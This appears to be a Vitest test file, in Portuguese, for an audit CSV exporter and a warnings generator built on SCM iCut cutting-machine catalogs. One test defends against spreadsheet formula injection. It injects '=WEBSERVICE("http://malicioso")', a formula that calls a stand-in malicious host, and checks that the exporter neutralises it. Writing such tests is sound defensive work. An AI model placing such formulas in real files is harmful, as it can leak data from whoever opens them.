import { describe, expect, it } from "vitest";
import { scmIcutAuditCsv, scmIcutAuditWarnings } from "./scm-icut-audit";
import type { IcutCatalog } from "./scm-icut-catalog";

const sample = (): IcutCatalog => ({
  projectCode: "EXEMPLO", version: "2.1.3b82",
  materialCount: 2, programCount: 3, programCopies: 4,
  cutCount: 18, cutDataCount: 2,
  commands: { RY: 3, RX: 3, RU: 2, Y: 4, X: 3, P: 1, "U*": 1, "X*": 1 },
  unknownCommands: [],
  materials: [
    { code: "7002", description: "MDF Branco", type: "Branco", thickness: 15,
      width: 1840, length: 2740, programCount: 2, programCopies: 3,
      cutCount: 12, cutDataCount: 2, commands: { RY: 2, RX: 2, RU: 1, Y: 3, X: 2, P: 1, "U*": 1 },
      refilosX: [5, 15], refilosY: [9.2, 19.2], kerfMarkers: [4.2] },
    { code: "7001", description: "MDF Branco 6mm", type: "Branco", thickness: 6,
      width: 1840, length: 2740, programCount: 1, programCopies: 1,
      cutCount: 6, cutDataCount: 0, commands: { RY: 1, RX: 1, RU: 1, Y: 1, X: 1, "X*": 1 },
      refilosX: [5], refilosY: [9.2], kerfMarkers: [4.2] },
  ],
});

describe("SCM iCut: auditoria documental independente", () => {
  it("exporta uma linha por material e preserva espessura, medidas e marcadores", () => {
    const csv = scmIcutAuditCsv(sample());
    const rows = csv.replace(/^\uFEFF/, "").trim().split("\r\n");
    expect(rows).toHaveLength(3);
    expect(rows[0]).toContain('"Material_Codigo"');
    expect(rows[1]).toContain('"7002"');
    expect(rows[1]).toContain('"5 | 15"');
    expect(rows[1]).toContain('"9.2 | 19.2"');
    expect(rows[1]).toContain('"SOMENTE AUDITORIA; NAO HOMOLOGADO PARA MAQUINA"');
    expect(rows[2]).toContain('"7001"');
    expect(csv).not.toMatch(/G0[01]|M0[36]|<com.geeksystem/);
  });
  it("alerta sobre múltiplos materiais, comandos avançados, dados de etiqueta e refilos divergentes", () => {
    const warnings = scmIcutAuditWarnings(sample()).join(" ");
    expect(warnings).toMatch(/vários materiais/);
    expect(warnings).toContain("U*");
    expect(warnings).toMatch(/etiqueta/);
    expect(warnings).toMatch(/diferentes valores RY\/RX/);
    expect(warnings).toMatch(/não como semântica/);
  });
  it("protege células CSV que poderiam ser tratadas como fórmulas por planilhas", () => {
    const catalog = sample();
    catalog.projectCode = '=WEBSERVICE("http://malicioso")';
    catalog.materials[0]!.description = '+123';
    const csv = scmIcutAuditCsv(catalog);
    expect(csv).toContain('"\'=WEBSERVICE(');
    expect(csv).toContain('"\'+123"');
  });
  it("mantém o relatório independente dos arquivos de máquina", () => {
    const catalog = sample();
    const original = JSON.stringify(catalog);
    scmIcutAuditCsv(catalog);
    scmIcutAuditWarnings(catalog);
    expect(JSON.stringify(catalog)).toBe(original);
  });
});